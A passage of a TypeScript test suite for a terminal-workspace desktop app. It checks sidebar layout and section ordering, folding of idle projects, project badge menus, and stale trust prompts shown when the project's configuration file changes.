    expect(terminalRows(root)).toBe(0);
    panelDispose(app);
    root.remove();
  });

  it("a workspace command the backend restarted comes back onto its card, with its live pane, not as a terminal", async () => {
    const { api, root, app } = await threeCommands();
    // auto_restart: the backend closes the old run's terminal and starts the
    // new run under the same id, announcing it.
    drive(app).dropEntry(42, false);
    drive(app).applyCreated({
      term_id: 42,
      name: "alpha",
      kind: "process",
      project_id: null,
      agent_tool_id: null,
      parent_process_id: null,
    });
    expect(drive(app).entries.get(42)?.kind).toBe("workspace-command");
    expect(terminalRows(root)).toBe(0);
    // The card opens the live run (attached), not the stored record card.
    wsCard(root, "alpha").click();
    await FLUSH();
    expect(api.attachTerminal).toHaveBeenCalledWith(42, expect.anything());
    expect(selectedWsCards(root)).toEqual(["alpha"]);
    panelDispose(app);
    root.remove();
  });

  it("the mount reconcile files a running workspace command under its card, not under TERMINALS", async () => {
    const { api } = stubApi();
    vi.mocked(api.listWorkspaceCommands).mockResolvedValue([
      wsCmdDto("alpha", "node alpha.mjs", { status: "running", termId: 42 }),
    ]);
    vi.mocked(api.listTerminals).mockResolvedValue([
      { id: 42, name: "alpha", status: "running", exit_code: null, cols: 80, rows: 24, seq: 1, kind: "process", project_id: null, agent_tool_id: null },
    ]);
    const root = document.createElement("div");
    const app = new App({ root, api, confirm: async () => false });
    await app.mount();
    await FLUSH();
    expect(drive(app).entries.get(42)?.kind).toBe("workspace-command");
    expect(terminalRows(root)).toBe(0);
    panelDispose(app);
  });

  it("marks exactly the card whose pane is on screen, however the pane changed", async () => {
    const { root, app } = await threeCommands();
    // A click on a card.
    wsCard(root, "beta").click();
    expect(selectedWsCards(root)).toEqual(["beta"]);
    wsCard(root, "alpha").click();
    expect(selectedWsCards(root)).toEqual(["alpha"]);
    // A stopped command's card fronts its record card: only it is selected.
    wsCard(root, "gamma").click();
    expect(selectedWsCards(root)).toEqual(["gamma"]);
    // Then a click on the card above it brings that live pane back.
    wsCard(root, "beta").click();
    expect(selectedWsCards(root)).toEqual(["beta"]);
    // The keyboard (pane cycling) and a notification (which activates the
    // terminal directly) move the selection with the pane.
    drive(app).cycle(-1);
    expect(selectedWsCards(root)).toEqual(["alpha"]);
    drive(app).activate(43);
    expect(selectedWsCards(root)).toEqual(["beta"]);
    // A plain terminal (its TERMINALS row) on screen: no card is selected.
    await app.newShell();
    await FLUSH();
    expect(selectedWsCards(root)).toEqual([]);
    root.querySelector<HTMLElement>(".chappa-rail-list .chappa-rail-item")!.click();
    expect(selectedWsCards(root)).toEqual([]);
    drive(app).activate(42);
    expect(selectedWsCards(root)).toEqual(["alpha"]);
    panelDispose(app);
    root.remove();
  });
});

describe("App sidebar parts", () => {
  async function mounted(seed: Partial<Settings> = {}) {
    const { api } = stubApi();
    const settings = stubSettings(seed);
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({ root, api, settings: settings.store, confirm: async () => false });
    await app.mount();
    await FLUSH();
    const done = (): void => {
      panelDispose(app);
      root.remove();
    };
    return { api, settings, root, app, done };
  }
  const split = (root: HTMLElement): HTMLElement => root.querySelector<HTMLElement>(".chappa-rail .chappa-rail-split")!;
  const part = (root: HTMLElement, kind: string): HTMLElement | null =>
    root.querySelector<HTMLElement>(`.chappa-rail-${kind}-part`);

  it("splits the rail into a projects part and a Workspace part, each its own scroll container", async () => {
    const { root, done } = await mounted();
    const kids = [...split(root).children].map((k) => k.className);
    expect(kids).toEqual([
      "chappa-rail-part chappa-rail-projects-part",
      "chappa-rail-divider",
      "chappa-rail-part chappa-rail-workspace-part",
    ]);
    const projects = part(root, "projects")!;
    const workspace = part(root, "workspace")!;
    // Projects part: the tiles and the picker bar pinned, then the summary
    // rows and the expanded project in its own scroller.
    const matchesInOrder = (parent: Element, selectors: string[]): void => {
      const kids = [...parent.children];
      expect(kids.length).toBe(selectors.length);
      selectors.forEach((sel, i) => expect(kids[i].matches(sel), sel).toBe(true));
    };
    matchesInOrder(projects, [".chappa-badge-bar", ".chappa-project-bar", ".chappa-rail-scroll"]);
    const pScroll = projects.querySelector(".chappa-rail-scroll")!;
    expect(pScroll.querySelector(".chappa-project-summaries")).not.toBeNull();
    expect(pScroll.querySelector(".chappa-project-section")).not.toBeNull();
    // Workspace part: title, ACTIVE, COMMANDS, TERMINALS, AGENTS, in order,
    // in a scroller of its own.
    const wScroll = workspace.querySelector(".chappa-rail-scroll")!;
    expect(wScroll).not.toBe(pScroll);
    const body = wScroll.querySelector(".chappa-rail-part-body")!;
    matchesInOrder(body, [
      ".chappa-workspace-header",
      ".chappa-active-section",
      ".chappa-workspace-cmds",
      ".chappa-rail-header",
      ".chappa-rail-list",
      ".chappa-workspace-agents",
    ]);
    expect(wScroll.querySelector(".chappa-project-section")).toBeNull();
    expect(pScroll.querySelector(".chappa-active-section")).toBeNull();
    done();
  });

  it("applies Sidebar shows and Sidebar order live, without a restart", async () => {
    const { root, settings, done } = await mounted();
    await settings.store.update({ sidebarOrder: "workspace-first" });
    await FLUSH();
    expect([...split(root).children].map((k) => k.className)).toEqual([
      "chappa-rail-part chappa-rail-workspace-part",
      "chappa-rail-divider",
      "chappa-rail-part chappa-rail-projects-part",
    ]);
    await settings.store.update({ sidebarShows: "projects" });
    await FLUSH();
    expect(part(root, "workspace")).toBeNull();
    expect(root.querySelector(".chappa-rail-divider")).toBeNull();
    expect([...split(root).children]).toEqual([part(root, "projects")]);
    await settings.store.update({ sidebarShows: "workspace" });
    await FLUSH();
    expect(part(root, "projects")).toBeNull();
    expect(root.querySelector(".chappa-badge-bar")).toBeNull();
    expect([...split(root).children]).toEqual([part(root, "workspace")]);
    await settings.store.update({ sidebarShows: "both", sidebarOrder: "projects-first" });
    await FLUSH();
    expect(split(root).firstElementChild).toBe(part(root, "projects"));
    expect(split(root).lastElementChild).toBe(part(root, "workspace"));
    done();
  });

  it("starts with a stored layout", async () => {
    const { root, done } = await mounted({ sidebarShows: "both", sidebarOrder: "workspace-first" });
    expect(split(root).firstElementChild).toBe(part(root, "workspace"));
    done();
  });

  it("hiding a part stops and closes nothing: a new terminal still opens and keeps its row", async () => {
    const { api, root, app, settings, done } = await mounted();
    await app.newShell();
    await FLUSH();
    await settings.store.update({ sidebarShows: "projects" });
    await FLUSH();
    expect(api.closeTerminal).not.toHaveBeenCalled();
    // A terminal opened while the Workspace part is hidden still opens in the
    // main area; its row is kept, ready for when the part comes back.
    await app.newShell();
    await FLUSH();
    expect(root.querySelectorAll(".chappa-panel-host:not(.chappa-record-pane)").length).toBe(2);
    expect(part(root, "workspace")).toBeNull();
    const railList = (app as unknown as { railList: HTMLElement }).railList;
    expect(railList.querySelectorAll(".chappa-rail-item").length).toBe(2);
    await settings.store.update({ sidebarShows: "both" });
    await FLUSH();
    expect(part(root, "workspace")!.querySelectorAll(".chappa-rail-item").length).toBe(2);
    done();
  });

  it("a header menu inside a scrolled part scrolls its part so the whole menu shows", async () => {
    const { root, done } = await mounted();
    const menu = root.querySelector<HTMLElement>(".chappa-new-term-menu")!;
    expect(menu.closest(".chappa-rail-workspace-part .chappa-rail-scroll")).not.toBeNull();
    const reveal = vi.fn();
    menu.scrollIntoView = reveal;
    const toggle = [...root.querySelectorAll<HTMLButtonElement>(".chappa-rail-header .chappa-new-term")].find(
      (b) => b.textContent === "▾",
    )!;
    toggle.click();
    expect(menu.style.display).toBe("block");
    expect(reveal).toHaveBeenCalledWith({ block: "nearest" });
    done();
  });

  it("the project menu opens upward when the picker bar sits low and there is room above", async () => {
    const { root, done } = await mounted({ sidebarOrder: "workspace-first" });
    const menu = root.querySelector<HTMLElement>(".chappa-project-menu")!;
    const bar = menu.parentElement!;
    const rect = (top: number, height: number): DOMRect =>
      ({ top, bottom: top + height, height, left: 0, right: 0, width: 0, x: 0, y: top, toJSON: () => ({}) }) as DOMRect;
    const switcher = root.querySelector<HTMLButtonElement>(".chappa-project-switcher")!;
    bar.getBoundingClientRect = () => rect(window.innerHeight - 60, 40);
    menu.getBoundingClientRect = () => rect(window.innerHeight - 24, 200);
    switcher.click();
    expect(menu.style.display).toBe("block");
    expect(menu.classList.contains("chappa-menu-up")).toBe(true);
    switcher.click();
    // Room below: it opens downward again.
    bar.getBoundingClientRect = () => rect(10, 40);
    menu.getBoundingClientRect = () => rect(46, 200);
    switcher.click();
    expect(menu.classList.contains("chappa-menu-up")).toBe(false);
    done();
  });
});

describe("App projects part: idle projects fold away", () => {
  const IDLE_PROJECTS: ipc.ProjectInfoDto[] = [
    { id: 1, name: "alpha", path: "/p/alpha", icon: null, notificationLevel: null },
    { id: 2, name: "beta", path: "/p/beta", icon: null, notificationLevel: null },
    { id: 3, name: "gamma", path: "/p/gamma", icon: null, notificationLevel: null },
  ];
  // One command that does not start on open: every project opens idle.
  const IDLE_PROCESSES: ipc.ProjectProcessDto[] = [{ ...COLLIDING_PROCESSES[0], autoStart: false }];

  /** Three open idle projects, the last one (gamma) selected. */
  async function threeOpen(stored: Partial<Settings> = {}) {
    const settings = stubSettings(stored);
    const r = await multiProject({ projects: IDLE_PROJECTS, processes: IDLE_PROCESSES, settings: settings.store });
    for (const id of [1, 2, 3]) {
      await r.app.openProject(id);
      await FLUSH();
    }
    const appAny = r.app as unknown as {
      applyProcessStatus: (p: ipc.ProjectProcessStatusEvent) => void;
      aggregateBadge: (projectId: number, kind: "bell" | "activity") => void;
    };
    return { ...r, settings, appAny };
  }
  const listed = (root: HTMLElement): string[] =>
    [...summaries(root)].map((r) => r.querySelector(".chappa-project-summary-name")?.textContent ?? "");
  const idleLine = (root: HTMLElement) => root.querySelector<HTMLButtonElement>(".chappa-project-idle-line")!;
  const filterWrap = (root: HTMLElement) => root.querySelector<HTMLElement>(".chappa-project-filter-wrap")!;
  const filterBox = (root: HTMLElement) => root.querySelector<HTMLInputElement>(".chappa-project-filter")!;
  const chip = (root: HTMLElement, id: number) =>
    root.querySelector<HTMLButtonElement>(`.chappa-badge-bar-item[data-id="${id}"]`)!;
  const typeFilter = (root: HTMLElement, text: string): void => {
    filterBox(root).value = text;
    filterBox(root).dispatchEvent(new Event("input", { bubbles: true }));
  };
  const key = (el: HTMLElement, k: string): void => {
    el.dispatchEvent(new KeyboardEvent("keydown", { key: k, bubbles: true, cancelable: true }));
  };

  it("hides the idle projects by default behind an N idle projects line", async () => {
    const { root, app } = await threeOpen();
    expect(listed(root)).toEqual([]);
    expect(idleLine(root).hidden).toBe(false);
    expect(idleLine(root).textContent).toBe("2 idle projects");
    expect(filterWrap(root).hidden).toBe(false);
    // The selected project shows in full though nothing of it runs.
    expect(root.querySelector<HTMLElement>(".chappa-project-section")!.style.display).not.toBe("none");
    expect(root.querySelector(".chappa-project-name")?.textContent).toBe("gamma");
    panelDispose(app);
    root.remove();
  });

  it("shows the selected idle project, and folds it once another is selected", async () => {
    const { root, app } = await threeOpen();
    click(chip(root, 1));
    await FLUSH();
    expect(root.querySelector(".chappa-project-name")?.textContent).toBe("alpha");
    // Gamma is no longer selected and runs nothing: it folds with beta.
    expect(listed(root)).toEqual([]);
    expect(idleLine(root).textContent).toBe("2 idle projects");
    panelDispose(app);
    root.remove();
  });

  it("the filter box reveals an idle project by name, and Enter selects it", async () => {
    const { root, app } = await threeOpen();
    typeFilter(root, "  ALP ");
    expect(listed(root)).toEqual(["alpha"]);
    // The idle line steps aside while a filter is typed; the box stays.
    expect(idleLine(root).hidden).toBe(true);
    expect(filterWrap(root).hidden).toBe(false);
    typeFilter(root, "zzz");
    expect(listed(root)).toEqual([]);
    expect(filterWrap(root).hidden).toBe(false);
    typeFilter(root, "be");
    key(filterBox(root), "Enter");
    await FLUSH();
    expect(root.querySelector(".chappa-project-name")?.textContent).toBe("beta");
    expect(filterBox(root).value).toBe("");
    expect(listed(root)).toEqual([]);
    expect(idleLine(root).textContent).toBe("2 idle projects");
    panelDispose(app);
    root.remove();
  });

  it("the N idle projects line unfolds and folds them, and arrows skip folded rows", async () => {
    const { root, app, appAny } = await threeOpen();
    click(idleLine(root));
    expect(listed(root)).toEqual(["alpha", "beta"]);
    expect(idleLine(root).textContent).toBe("Hide 2 idle projects");
    expect(idleLine(root).getAttribute("aria-expanded")).toBe("true");
    click(idleLine(root));
    expect(listed(root)).toEqual([]);
    expect(idleLine(root).textContent).toBe("2 idle projects");

    // Folded again, only a busy row is listed, so the arrows stay on it.
    appAny.applyProcessStatus({ project_id: 2, name: "server", status: "running", exit_code: null, term_id: null });
    expect(listed(root)).toEqual(["beta"]);
    filterBox(root).focus();
    key(filterBox(root), "ArrowDown");
    const betaExpand = summaries(root)[0].querySelector<HTMLButtonElement>(".chappa-project-summary-expand")!;
    expect(document.activeElement).toBe(betaExpand);
    key(betaExpand, "ArrowDown");
    expect(document.activeElement).toBe(betaExpand);
    key(betaExpand, "ArrowUp");
    expect(document.activeElement).toBe(filterBox(root));
    panelDispose(app);
    root.remove();
  });

  it("with the setting off every open project is listed, as before", async () => {
    const { root, app, settings } = await threeOpen({ sidebarHideIdleProjects: false });
    expect(listed(root)).toEqual(["alpha", "beta"]);
    expect(idleLine(root).hidden).toBe(true);
    expect(filterWrap(root).hidden).toBe(true);
    // Turning it on folds them at once.
    await settings.store.update({ sidebarHideIdleProjects: true });
    expect(listed(root)).toEqual([]);
    expect(idleLine(root).hidden).toBe(false);
    await settings.store.update({ sidebarHideIdleProjects: false });
    expect(listed(root)).toEqual(["alpha", "beta"]);
    panelDispose(app);
    root.remove();
  });

  it("a project that starts something shows at once, and folds when it stops", async () => {
    const { root, app, appAny } = await threeOpen();
    appAny.applyProcessStatus({ project_id: 1, name: "server", status: "starting", exit_code: null, term_id: null });
    expect(listed(root)).toEqual(["alpha"]);
    expect(idleLine(root).textContent).toBe("1 idle project");
    appAny.applyProcessStatus({ project_id: 1, name: "server", status: "running", exit_code: null, term_id: null });
    expect(listed(root)).toEqual(["alpha"]);
    expect(summaries(root)[0].querySelector(".chappa-project-pill")?.textContent).toBe("1/1");
    appAny.applyProcessStatus({ project_id: 1, name: "server", status: "stopped", exit_code: 0, term_id: null });
    expect(listed(root)).toEqual([]);
    expect(idleLine(root).textContent).toBe("2 idle projects");
    panelDispose(app);
    root.remove();
  });

  it("a project that needs attention shows, and its bell is on the row", async () => {
    const { root, app, appAny } = await threeOpen();
    appAny.aggregateBadge(2, "bell");
    expect(listed(root)).toEqual(["beta"]);
    expect(summaries(root)[0].querySelector<HTMLElement>(".chappa-rail-bell")!.style.display).toBe("inline");
    // Mere hidden output is not attention: the row stays folded.
    appAny.aggregateBadge(1, "activity");
    expect(listed(root)).toEqual(["beta"]);
    panelDispose(app);
    root.remove();
  });
});

describe("App window layout", () => {
  async function mounted(seed: Partial<Settings> = {}) {
    const { api } = stubApi();
    const settings = stubSettings(seed);
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({ root, api, settings: settings.store, confirm: async () => false });
    await app.mount();
    await FLUSH();
    const done = (): void => {
      panelDispose(app);
      root.remove();
    };
    return { api, settings, root, app, done };
  }
  const rail = (root: HTMLElement): HTMLElement => root.querySelector<HTMLElement>(".chappa-rail")!;
  const bar = (root: HTMLElement): HTMLElement => root.querySelector<HTMLElement>(".chappa-activity-bar")!;
  const grip = (root: HTMLElement): HTMLElement => root.querySelector<HTMLElement>(".chappa-sidebar-grip")!;
  const width = (root: HTMLElement): string => rail(root).style.getPropertyValue("--chappa-sidebar-width");
  /** The Workspace part's sections, top to bottom, by their own classes. */
  const workspaceOrder = (root: HTMLElement): string[] =>
    [...root.querySelector(".chappa-rail-workspace-part .chappa-rail-part-body")!.children].map((el) =>
      el.classList.contains("chappa-workspace-header")
        ? "title"
        : el.classList.contains("chappa-active-section")
          ? "active"
          : el.classList.contains("chappa-workspace-cmds")
            ? "commands"
            : el.classList.contains("chappa-rail-header")
              ? "terminals"
              : el.classList.contains("chappa-rail-list")
                ? "terminal-rows"
                : el.classList.contains("chappa-workspace-agents")
                  ? "agents"
                  : el.className,
    );
  const projectOrder = (root: HTMLElement): string[] =>
    [...root.querySelector(".chappa-project-section")!.children].map((el) =>
      el.classList.contains("chappa-project-header")
        ? "header"
        : el.classList.contains("chappa-project-terms")
          ? "terminals"
          : el.classList.contains("chappa-project-yml-error")
            ? "yml-error"
            : el.classList.contains("chappa-project-processes")
              ? "commands"
              : el.classList.contains("chappa-project-agents")
                ? "agents"
                : el.classList.contains("chappa-scratchpads")
                  ? "scratchpads"
                  : el.className,
    );

  it("starts with the bar and the sidebar on the left, the edge handle right after the sidebar", async () => {
    const { root, done } = await mounted();
    expect(root.dataset.nav).toBe("left");
    expect(root.dataset.sidebar).toBe("left");
    expect(bar(root).dataset.position).toBe("left");
    expect(rail(root).nextElementSibling).toBe(grip(root));
    expect(grip(root).nextElementSibling?.classList.contains("chappa-stack")).toBe(true);
    expect(width(root)).toBe("");
    expect(workspaceOrder(root)).toEqual(["title", "active", "commands", "terminals", "terminal-rows", "agents"]);
    expect(projectOrder(root)).toEqual(["header", "terminals", "yml-error", "commands", "agents", "scratchpads"]);
    done();
  });

  it("moves the bar and the sidebar live, and keeps the sidebar to half the window", async () => {
    const { root, settings, done } = await mounted();
    await settings.store.update({ navBarPosition: "bottom", sidebarSide: "right", sidebarWidth: 320 });
    await FLUSH();
    expect(root.dataset.nav).toBe("bottom");
    expect(root.dataset.sidebar).toBe("right");
    expect(bar(root).dataset.position).toBe("bottom");
    expect(bar(root).classList.contains("chappa-nav-horizontal")).toBe(true);
    expect(width(root)).toBe("320px");
    await settings.store.update({ sidebarWidth: 2000 });
    await FLUSH();
    expect(width(root)).toBe(`${Math.floor(window.innerWidth / 2)}px`);
    done();
  });

  it("stores the width a drag of the sidebar's edge ends at", async () => {
    const { root, settings, done } = await mounted();
    const press = (target: EventTarget, type: string, clientX: number): void => {
      target.dispatchEvent(new MouseEvent(type, { bubbles: true, cancelable: true, button: 0, clientX }));
    };
    press(grip(root), "pointerdown", 260);
    press(window, "pointermove", 330);
    press(window, "pointerup", 330);
    await FLUSH();
    expect(settings.store.get().sidebarWidth).toBe(330);
    expect(width(root)).toBe("330px");
    grip(root).dispatchEvent(new MouseEvent("dblclick", { bubbles: true }));
    await FLUSH();
    expect(settings.store.get().sidebarWidth).toBe(260);
    expect(width(root)).toBe("");
    done();
  });

  it("draws a stored section order, ignoring ids it does not know", async () => {
    const { root, done } = await mounted({
      sidebarSectionOrder: ["workspace.agents", "no.such-section", "workspace.active", "project.scratchpads", "project.terminals"],
    });
    // Sections the list does not name go to their built-in places.
    expect(workspaceOrder(root)).toEqual(["title", "agents", "active", "commands", "terminals", "terminal-rows"]);
    expect(projectOrder(root)).toEqual(["header", "scratchpads", "terminals", "yml-error", "commands", "agents"]);
    done();
  });

  it("moves a section from its header's menu, remembers it, and Reset layout puts it back", async () => {
    const { root, settings, done } = await mounted();
    const header = root.querySelector<HTMLElement>(".chappa-active-header")!;
    header.dispatchEvent(new MouseEvent("contextmenu", { bubbles: true, cancelable: true, clientX: 10, clientY: 10 }));
    const menu = root.querySelector<HTMLElement>(".chappa-section-menu")!;
    expect(menu.style.display).toBe("block");
    menu.querySelector<HTMLButtonElement>('[data-action="move-down"]')!.click();
    expect(workspaceOrder(root)).toEqual(["title", "commands", "active", "terminals", "terminal-rows", "agents"]);
    await FLUSH();
    const stored = settings.store.get().sidebarSectionOrder;
    expect(stored.slice(0, 4)).toEqual(["workspace.commands", "workspace.active", "workspace.terminals", "workspace.agents"]);
    // The workspace TERMINALS section moves as one: header and rows.
    const terminals = root.querySelector<HTMLElement>(".chappa-rail-workspace-part .chappa-rail-header")!;
    terminals.focus();
    terminals.dispatchEvent(new KeyboardEvent("keydown", { key: "ArrowUp", altKey: true, bubbles: true, cancelable: true }));
    expect(workspaceOrder(root)).toEqual(["title", "commands", "terminals", "terminal-rows", "active", "agents"]);
    expect(document.activeElement).toBe(terminals);
    await FLUSH();
    await settings.store.update({ navBarPosition: "top", sidebarWidth: 400 });
    await FLUSH();
    expect(workspaceOrder(root)).toEqual(["title", "commands", "terminals", "terminal-rows", "active", "agents"]);
    await settings.store.update(resetLayoutPatch());
    await FLUSH();
    expect(workspaceOrder(root)).toEqual(["title", "active", "commands", "terminals", "terminal-rows", "agents"]);
    expect(root.dataset.nav).toBe("left");
    expect(width(root)).toBe("");
    done();
  });

  it("a header still folds its section on a click, and on Enter once focused", async () => {
    const { root, done } = await mounted();
    const header = root.querySelector<HTMLElement>(".chappa-active-header")!;
    const list = root.querySelector<HTMLElement>(".chappa-active-list")!;
    const before = list.hidden;
    header.click();
    expect(list.hidden).toBe(!before);
    header.focus();
    header.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
    expect(list.hidden).toBe(before);
    done();
  });
});

// --- one live trust prompt per project file -------------------------

describe("trust prompts follow the newest content", () => {
  // Dialogs another test left open would be counted here.
  beforeEach(() => document.querySelectorAll(".chappa-dialog-backdrop").forEach((e) => e.remove()));

  /** An open app whose project 1 is trusted, with the real trust dialog
   *  (no confirmProjectTrust override) unless `confirmProjectTrust` is given. */
  async function openTrusted(extra: Partial<AppOptions> = {}) {
    const { api, calls } = projectApi();
    const confirmed: Array<[number, boolean, string | undefined]> = [];
    api.confirmProjectTrust = vi.fn(async (id: number, run: boolean, hash?: string) => {
      confirmed.push([id, run, hash]);
    });
    const shown: string[] = [];
    const root = document.createElement("div");
    document.body.appendChild(root);
    const app = new App({ root, api, confirm: async () => false, showError: async (m) => void shown.push(m), staleTrustGraceMs: 0, ...extra });
    await app.mount();
    await app.openProject(1);
    await FLUSH();
    const d = ymlDrive(app);
    const reload = (hash: string, line: string) =>
      d.applyYmlReloaded({ project_id: 1, error: null, trust_pending: true, trust_prompt: promptOf([line]), trust_hash: hash });
    const dialogs = () => [...document.querySelectorAll<HTMLElement>(".chappa-trust-dialog")];
    const done = () => {
      for (const b of document.querySelectorAll<HTMLButtonElement>(".chappa-dialog-cancel")) b.click();
      panelDispose(app);
      root.remove();
    };
    return { app, api, calls, confirmed, shown, root, reload, dialogs, done };
  }

  it("two reloads in a row show one prompt, with the second content and a note that the file changed again", async () => {
    const t = await openTrusted();
    await t.reload("h1", "py first.py");
    await FLUSH();
    await t.reload("h2", "py second.py");
    await FLUSH();
    expect(t.dialogs().length).toBe(1);
    const text = t.dialogs()[0].textContent ?? "";
    expect(text).toContain("py second.py");
    expect(text).not.toContain("py first.py");
    expect(t.dialogs()[0].querySelector(".chappa-trust-notice")?.textContent).toContain("changed again");
    expect(t.confirmed).toEqual([]);
    t.done();
  });

  it("a trust answer is sent with the hash of the prompt the person was shown", async () => {
    const t = await openTrusted();
    await t.reload("h1", "py first.py");
    await FLUSH();
    await t.reload("h2", "py second.py");
    await FLUSH();
    t.dialogs()[0].querySelector<HTMLButtonElement>(".chappa-dialog-ok")!.click();
    await FLUSH();
    await FLUSH();
    expect(t.confirmed).toEqual([[1, true, "h2"]]);
    expect(t.dialogs().length).toBe(0);
    t.done();
  });

  it("a superseded trust prompt never confirms, even when its dialog still answers Run", async () => {
    // A prompt that ignores being replaced and answers Run late: that answer
    // must never reach the backend.
    const pending: Array<(v: boolean) => void> = [];
    const t = await openTrusted({
      confirmProjectTrust: () => new Promise<boolean>((resolve) => pending.push(resolve)),
    });
    await t.reload("h1", "py first.py");
    await FLUSH();
    await t.reload("h2", "py second.py");
    await FLUSH();
    expect(pending.length).toBe(2);
    pending[0](true);
    await FLUSH();
    await FLUSH();
    expect(t.confirmed).toEqual([]);
    pending[1](true);
    await FLUSH();
    await FLUSH();
    expect(t.confirmed).toEqual([[1, true, "h2"]]);
    t.done();
  });

  it("the same content's prompt is not opened twice", async () => {
    const t = await openTrusted();
    await t.reload("h1", "py first.py");
    await FLUSH();
    await t.reload("h1", "py first.py");
    await FLUSH();
    expect(t.dialogs().length).toBe(1);
    expect(t.dialogs()[0].querySelector(".chappa-trust-notice")).toBeNull();
    t.done();
  });

  it("a stale refusal while a newer prompt is open opens no error dialog and no toast", async () => {
    const t = await openTrusted();
    let refuse!: (e: Error) => void;
    (t.api.confirmProjectTrust as ReturnType<typeof vi.fn>).mockImplementationOnce(
      () => new Promise<void>((_, reject) => (refuse = reject)),
    );
    await t.reload("h1", "py first.py");
    await FLUSH();
    // Run on the first prompt: the answer is on its way (a security key
    // touch, say) when the file changes again.
    t.dialogs()[0].querySelector<HTMLButtonElement>(".chappa-dialog-ok")!.click();
    await FLUSH();
    await t.reload("h2", "py second.py");
    await FLUSH();
    refuse(new Error("chappa.yml changed after the prompt was shown; nothing was trusted"));
    await FLUSH();
    await FLUSH();
    expect(t.shown).toEqual([]);
    expect(t.root.querySelectorAll(".chappa-toast").length).toBe(0);
    expect(document.querySelectorAll(".chappa-dialog-backdrop").length).toBe(1);
    expect(t.dialogs()[0].textContent).toContain("py second.py");
    t.done();
  });

  it("a stale refusal with nothing newer says so in a toast, not a dialog", async () => {
    const t = await openTrusted();
    (t.api.confirmProjectTrust as ReturnType<typeof vi.fn>).mockImplementationOnce(async () => {
      throw new Error("chappa.yml changed after the prompt was shown; nothing was trusted");
    });
    await t.reload("h1", "py first.py");
    await FLUSH();
    t.dialogs()[0].querySelector<HTMLButtonElement>(".chappa-dialog-ok")!.click();
    await FLUSH();
    await FLUSH();
    await FLUSH();
    expect(t.shown).toEqual([]);
    expect(document.querySelectorAll(".chappa-dialog-backdrop").length).toBe(0);
    const toasts = [...t.root.querySelectorAll(".chappa-toast")].map((e) => e.textContent ?? "");
    expect(toasts.some((x) => x.includes("nothing was trusted"))).toBe(true);
    t.done();
  });

  it("a reload of trusted content closes a prompt about older content without answering it", async () => {
    const t = await openTrusted();
    await t.reload("h1", "py first.py");
    await FLUSH();
    await ymlDrive(t.app).applyYmlReloaded({ project_id: 1, error: null, trust_pending: false, trust_hash: "h0" });
    await FLUSH();
    expect(t.dialogs().length).toBe(0);
    expect(t.confirmed).toEqual([]);
    t.done();
  });
});

// --- the badge's project menu, open or closed, and the one identity editor ---

describe("App badge menu and identity editor", () => {
  const badgeTile = (root: HTMLElement, id: number): HTMLButtonElement =>
    root.querySelector<HTMLButtonElement>(`.chappa-badge-bar-item[data-id="${id}"]`)!;
  const menuLabels = (root: HTMLElement): string[] =>
    [...root.querySelectorAll<HTMLButtonElement>(".chappa-project-ctx .chappa-row-menu-item")].map((i) => i.textContent ?? "");

  it("a closed project's badge opens a menu: Open, Edit project…, Remove from list…", async () => {
    const { calls, root, app } = await multiProject();
    await app.openProject(1);
    await FLUSH();
    const menu = root.querySelector<HTMLElement>(".chappa-project-ctx")!;
    contextMenu(badgeTile(root, 2));
    expect(menu.style.display).toBe("block");
    expect(menuLabels(root)).toEqual(["Open", "Edit project…", "Remove from list…"]);
    // The open project's badge keeps the open project's menu.
    menu.style.display = "none";
    contextMenu(badgeTile(root, 1));
    expect(menuLabels(root)).toEqual(["Edit project…", "Close project", "Remove project…"]);
    // Open from the closed badge's menu opens it.
    contextMenu(badgeTile(root, 2));
    root.querySelector<HTMLButtonElement>('.chappa-project-ctx [data-action="Open"]')!.click();
    await FLUSH();
    await FLUSH();
    expect(calls.openProject).toEqual([1, 2]);
    expect(menu.style.display).toBe("none");
    panelDispose(app);
    root.remove();
  });

  it("Remove from list… on a closed badge runs the remove flow", async () => {
    const { calls, root, app } = await multiProject();
    const confirmSpy = vi.spyOn(app as unknown as { confirmProjectRemove: () => Promise<boolean> }, "confirmProjectRemove");
    confirmSpy.mockResolvedValue(true);
    contextMenu(badgeTile(root, 2));
    root.querySelector<HTMLButtonElement>('.chappa-project-ctx [data-action="Remove from list…"]')!.click();
    await FLUSH();
    await FLUSH();
    expect(calls.removeProject).toEqual([2]);
    expect(badgeTile(root, 2)).toBeNull();
    panelDispose(app);
    root.remove();
  });

  it("Edit project… from a closed badge changes the name, initials and colour, and the badge bar follows", async () => {
    const { api, calls, root, app } = await multiProject();
    contextMenu(badgeTile(root, 2));
    root.querySelector<HTMLButtonElement>('.chappa-project-ctx [data-action="Edit project…"]')!.click();
    const pane = app.editPaneElement!;
    expect(pane.style.display).toBe("flex");
    const name = pane.querySelector<HTMLInputElement>('[data-field="name"]')!;
    const initials = pane.querySelector<HTMLInputElement>('[data-field="initials"]')!;
    expect(name.value).toBe("health");
    expect(initials.placeholder).toBe("HE");

    name.value = "Lab cluster";
    name.dispatchEvent(new Event("input"));
    // The preview follows the typing before anything is saved.
    expect(pane.querySelector('[data-role="badge-preview"]')?.textContent).toBe("LC");
    name.dispatchEvent(new Event("change"));
    await FLUSH();
    expect(calls.renameProject).toEqual([[2, "Lab cluster"]]);
    expect(badgeTile(root, 2).querySelector(".chappa-project-badge")?.textContent).toBe("LC");

    initials.value = "lx";
    initials.dispatchEvent(new Event("change"));
    await FLUSH();
    expect(api.setProjectIdentity).toHaveBeenLastCalledWith(2, "LX", null);
    expect(badgeTile(root, 2).querySelector(".chappa-project-badge")?.textContent).toBe("LX");

    pane.querySelector<HTMLButtonElement>('[data-field="color"] [data-color="teal"]')!.click();
    await FLUSH();
    expect(api.setProjectIdentity).toHaveBeenLastCalledWith(2, "LX", "teal");
    expect(badgeTile(root, 2).querySelector<HTMLElement>(".chappa-project-badge")?.dataset.color).toBe("teal");
    expect(pane.querySelector('[data-field="color"] [data-color="teal"]')?.getAttribute("aria-checked")).toBe("true");
    panelDispose(app);
    root.remove();
  });

  it("the Edit page of a closed project says Closed, claims no validity, and offers Open", async () => {
    const { calls, root, app } = await multiProject();
    app.openEditPane(2);
    const pane = app.editPaneElement!;
    const counts = (): string | null | undefined => pane.querySelector('[data-value="counts"]')?.textContent;
    const open = pane.querySelector<HTMLButtonElement>(".chappa-edit-open")!;
    expect(counts()).toBe("Closed");
    expect(pane.textContent).toContain("Not checked while closed");
    expect(pane.textContent).not.toContain("Valid");
    expect(open.style.display).not.toBe("none");
    open.click();
